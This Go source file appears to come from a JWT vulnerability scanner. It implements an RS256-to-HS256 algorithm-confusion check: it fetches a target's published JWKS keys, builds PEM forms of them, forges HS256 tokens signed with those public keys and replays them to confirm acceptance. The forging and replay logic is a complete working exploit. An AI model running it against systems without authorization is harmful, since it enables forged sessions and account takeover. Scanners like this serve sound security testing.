package jwtscan

// RS256->HS256 (asymmetric->HMAC) algorithm-confusion.
//
// The classic attack: a server issues RS256/ES256 (asymmetric) JWTs and
// its verification library trusts the token header's own "alg" field to
// pick the verification routine. If an attacker re-signs the token as
// HS256 and the server feeds its RSA/EC *public* key bytes into HMAC
// verification, the attacker -- who also has the public key -- can forge
// any token at will, with no private key and no secret to guess.
//
// jwtscan.go's package doc historically skipped this "because the
// server's public key isn't reliably obtainable here." That premise is
// now mostly false: the signing public key is routinely published at the
// target's own /.well-known/jwks.json, or via the OIDC discovery
// document (/.well-known/openid-configuration -> jwks_uri). This file
// fetches it from the target itself, reconstructs the RSA/EC public key,
// serializes it to the exact PEM forms real libraries hand to HMAC
// verification, forges an HS256 token, and confirms acceptance through
// this package's OWN proven forge-and-replay oracle (two baselines +
// reproduce-twice + block-page guards) -- never on mere acceptance, and
// never fabricated: if no JWKS/public key is obtainable, or the forgery
// isn't confirmed, this returns nothing.

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"io"
	"math/big"
	"net/http"
	"net/url"
	"strings"
)

// isAsymmetricAlg reports whether alg is an asymmetric (public/private
// keypair) JWS algorithm -- the only family vulnerable to this confusion.
// HS* (already symmetric) and "none" are handled by other checks.
func isAsymmetricAlg(alg string) bool {
	switch strings.ToUpper(alg) {
	case "RS256", "RS384", "RS512",
		"PS256", "PS384", "PS512",
		"ES256", "ES384", "ES512":
		return true
	}
	return false
}

// jwksKey is one JSON Web Key; only the fields needed to reconstruct an
// RSA or EC public key are decoded.
type jwksKey struct {
	Kty string `json:"kty"`
	Kid string `json:"kid"`
	N   string `json:"n"` // RSA modulus (base64url)
	E   string `json:"e"` // RSA exponent (base64url)
	Crv string `json:"crv"`
	X   string `json:"x"` // EC x coordinate (base64url)
	Y   string `json:"y"` // EC y coordinate (base64url)
}

type jwksDoc struct {
	Keys []jwksKey `json:"keys"`
}

type oidcDoc struct {
	JwksURI string `json:"jwks_uri"`
}

// fetchJSONInto GETs url (reusing the package's proxy/rate-limit/TLS
// replay client) and JSON-decodes a successful response into out. Only
// 2xx responses are decoded; anything else is treated as "not available."
func fetchJSONInto(ctx context.Context, url string, out any) bool {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return false
	}
	req.Header.Set("Accept", "application/json")
	resp, err := newReplayClient(ctx).Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return false
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return false
	}
	return json.Unmarshal(body, out) == nil
}

// fetchJWKSKeys fetches the target's signing public keys from the two
// standard, unauthenticated locations: the OIDC discovery document's
// jwks_uri, and /.well-known/jwks.json directly. Returns nil if neither
// yields a key (in which case the whole check reports nothing -- honest).
func fetchJWKSKeys(ctx context.Context, targetURL string) []jwksKey {
	u, err := url.Parse(targetURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return nil
	}
	origin := u.Scheme + "://" + u.Host

	var keys []jwksKey
	seenJWKS := map[string]bool{}
	addFrom := func(jwksURL string) {
		if jwksURL == "" || seenJWKS[jwksURL] {
			return
		}
		seenJWKS[jwksURL] = true
		var doc jwksDoc
		if fetchJSONInto(ctx, jwksURL, &doc) {
			keys = append(keys, doc.Keys...)
		}
	}

	// 1) OIDC / OAuth AS metadata -> jwks_uri (RFC 8414 is the OAuth twin)
	for _, meta := range []string{"/.well-known/openid-configuration", "/.well-known/oauth-authorization-server"} {
		var oidc oidcDoc
		if fetchJSONInto(ctx, origin+meta, &oidc) {
			addFrom(resolveRef(u, oidc.JwksURI))
		}
	}
	// 2) conventional JWKS locations, directly. /jwks.json at the root was
	// found missing live (PortSwigger's algorithm-confusion lab publishes
	// there); the rest are the framework defaults (Spring Authorization
	// Server /oauth2/jwks, Okta/Auth0-style /oauth/jwks & /.well-known/jwks,
	// generic /api/... mounts). Each is only trusted if it parses as a JWKS.
	for _, p := range jwksWellKnownPaths {
		addFrom(origin + p)
	}

	return keys
}

var jwksWellKnownPaths = []string{
	"/.well-known/jwks.json", "/jwks.json", "/.well-known/jwks", "/jwks",
	"/oauth2/jwks", "/oauth/jwks", "/oauth2/v1/keys", "/oauth/discovery/keys",
	"/api/jwks.json", "/api/.well-known/jwks.json", "/auth/jwks.json", "/keys", "/.well-known/keys",
}

// resolveRef resolves a possibly-relative jwks_uri against the page URL.
func resolveRef(base *url.URL, ref string) string {
	if ref == "" {
		return ""
	}
	r, err := url.Parse(ref)
	if err != nil {
		return ""
	}
	return base.ResolveReference(r).String()
}

// pemSecretsForKey reconstructs the public key described by k and returns
// the candidate HMAC-secret strings a confused server would actually use:
// the key serialized to PEM. Both the SubjectPublicKeyInfo ("PUBLIC KEY",
// PKIX) and, for RSA, the PKCS#1 ("RSA PUBLIC KEY") encodings are tried,
// each in the two forms that trip real deployments up -- WITH the
// trailing newline that pem.EncodeToMemory emits (what code gets when it
// passes the PEM straight through) and WITHOUT it (what you get reading a
// trimmed .pem file or an env var). Returns nil for a key that can't be
// reconstructed.
func pemSecretsForKey(k jwksKey) []string {
	var ders []pemDER
	switch strings.ToUpper(k.Kty) {
	case "RSA":
		pub, ok := rsaPubFromJWK(k)
		if !ok {
			return nil
		}
		if pkix, err := x509.MarshalPKIXPublicKey(pub); err == nil {
			ders = append(ders, pemDER{"PUBLIC KEY", pkix})
		}
		ders = append(ders, pemDER{"RSA PUBLIC KEY", x509.MarshalPKCS1PublicKey(pub)})
	case "EC":
		pub, ok := ecPubFromJWK(k)
		if !ok {
			return nil
		}
		if pkix, err := x509.MarshalPKIXPublicKey(pub); err == nil {
			ders = append(ders, pemDER{"PUBLIC KEY", pkix})
		}
	default:
		return nil
	}

	var secrets []string
	for _, d := range ders {
		full := string(pem.EncodeToMemory(&pem.Block{Type: d.typ, Bytes: d.der})) // trailing "\n"
		if full == "" {
			continue
		}
		secrets = append(secrets, full)
		if trimmed := strings.TrimRight(full, "\n"); trimmed != full {
			secrets = append(secrets, trimmed)
		}
	}
	return secrets
}

type pemDER struct {
	typ string
	der []byte
}

func rsaPubFromJWK(k jwksKey) (*rsa.PublicKey, bool) {
	nb, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(k.N, "="))
	if err != nil || len(nb) == 0 {
		return nil, false
	}
	eb, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(k.E, "="))
	if err != nil || len(eb) == 0 {
		return nil, false
	}
	e := new(big.Int).SetBytes(eb).Int64()
	if e <= 0 {
		return nil, false
	}
	return &rsa.PublicKey{N: new(big.Int).SetBytes(nb), E: int(e)}, true
}

func ecPubFromJWK(k jwksKey) (*ecdsa.PublicKey, bool) {
	var curve elliptic.Curve
	switch k.Crv {
	case "P-256":
		curve = elliptic.P256()
	case "P-384":
		curve = elliptic.P384()
	case "P-521":
		curve = elliptic.P521()
	default:
		return nil, false
	}
	xb, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(k.X, "="))
	if err != nil || len(xb) == 0 {
		return nil, false
	}
	yb, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(k.Y, "="))
	if err != nil || len(yb) == 0 {
		return nil, false
	}
	x := new(big.Int).SetBytes(xb)
	y := new(big.Int).SetBytes(yb)
	if !curve.IsOnCurve(x, y) {
		return nil, false // a point not on the named curve can't be a real public key
	}
	return &ecdsa.PublicKey{Curve: curve, X: x, Y: y}, true
}

// TestAlgConfusion forges an HS256 token from an asymmetric (RS*/PS*/ES*)
// token t, using the target's OWN published public key (fetched from its
// JWKS) as the HMAC secret, and confirms acceptance through this
// package's proven forge-and-replay oracle. It is invoked from
// TestNoneAlgorithm (the existing scan.go entry point) so no scan wiring
// change is needed; it is exported so it can be unit-tested and reused
// directly.
//
// FP-safe by design: it reuses captureBaseline + replayAndReproduce +
// looksAuthenticated unchanged -- the exact two-baseline, reproduce-twice
// oracle the rest of this package relies on. Exploited:true is returned
// ONLY when the forged HS256 token is accepted AND reproduces, matching
// the real-token baseline while differing from the no-credentials one (a
// properly-verifying server rejects the forgery, which then looks like
// the no-auth baseline -> not reported). If no public key is obtainable,
// or nothing is confirmed, it returns an empty Finding (Title == "").
func TestAlgConfusion(ctx context.Context, t Token, targetURL string) Finding {
	if targetURL == "" {
		return Finding{}
	}
	header, payload, _, _, ok := Decode(t.Raw)
	if !ok {
		return Finding{}
	}
	alg, _ := header["alg"].(string)
	if !isAsymmetricAlg(alg) {
		return Finding{} // only asymmetric tokens are confusable -- HS*/none handled elsewhere
	}

	keys := fetchJWKSKeys(ctx, targetURL)
	if len(keys) == 0 {
		return Finding{} // no public key obtainable -> report nothing (honest, never fabricated)
	}

	// Try the key whose kid matches the token's header first (if any),
	// then the rest -- a deployment may publish several keys.
	kid, _ := header["kid"].(string)
	ordered := make([]jwksKey, 0, len(keys))
	if kid != "" {
		for _, k := range keys {
			if k.Kid == kid {
				ordered = append(ordered, k)
			}
		}
	}
	for _, k := range keys {
		if kid == "" || k.Kid != kid {
			ordered = append(ordered, k)
		}
	}

	var secrets []string
	seen := map[string]bool{}
	for _, k := range ordered {
		for _, s := range pemSecretsForKey(k) {
			if !seen[s] {
				seen[s] = true
				secrets = append(secrets, s)
			}
		}
	}
	if len(secrets) == 0 {
		return Finding{}
	}

	carrier := CarrierFor(t)
	bl, err := captureBaseline(ctx, targetURL, carrier, t.Raw)
	if err != nil {
		return Finding{}
	}
	// If the endpoint responds identically with and without real
	// credentials, no replay-based verdict is meaningful -- don't guess.
	if bl.realAuthStatus == bl.noAuthStatus && closeEnough(bl.realAuthLen, bl.noAuthLen) {
		return Finding{}
	}

	// Forge with the SAME claims and alg=HS256. Keeping the claims lets us
	// confirm through looksAuthenticated -- the TIGHTEST oracle, which
	// requires the forged response to EXACTLY match the real-token
	// baseline (and differ from no-auth). That alone proves the signature
	// check is fully bypassed (an attacker can mint a token the server
	// treats identically to the legitimate one), which is the whole
	// vulnerability; escalating claims instead would force the looser
	// acceptedAsAuthenticated oracle, so it isn't done here.
	forgedHeader := map[string]any{}
	for k, v := range header {
		forgedHeader[k] = v
	}
	forgedHeader["alg"] = "HS256"

	for _, secret := range secrets {
		forged, err := Resign(forgedHeader, payload, secret)
		if err != nil {
			continue
		}
		yes, undecidable, _, _, raw, err := replayAndReproduce(ctx, targetURL, carrier, forged, bl, looksAuthenticated)
		if err != nil || undecidable || !yes {
			continue
		}
		return Finding{
			Title:     "JWT RS256->HS256 algorithm-confusion forgery accepted",
			Severity:  SeverityHigh,
			Exploited: true,
			Description: "A token from " + t.Source + " is signed with the asymmetric algorithm " + alg +
				", but " + targetURL + " accepted a forged copy re-signed as HS256 using the server's own RSA/EC public key " +
				"(fetched from its published JWKS) as the HMAC secret -- and responded exactly as it does for the real token, " +
				"while rejecting no-credential requests. The signing key is public, so anyone can forge a fully-valid session this way, " +
				"no private key or secret required.",
			Evidence:   forged,
			URL:        targetURL,
			RawRequest: raw,
		}
	}
	return Finding{} // public key fetched, but the forgery was not accepted/reproduced -> nothing
}
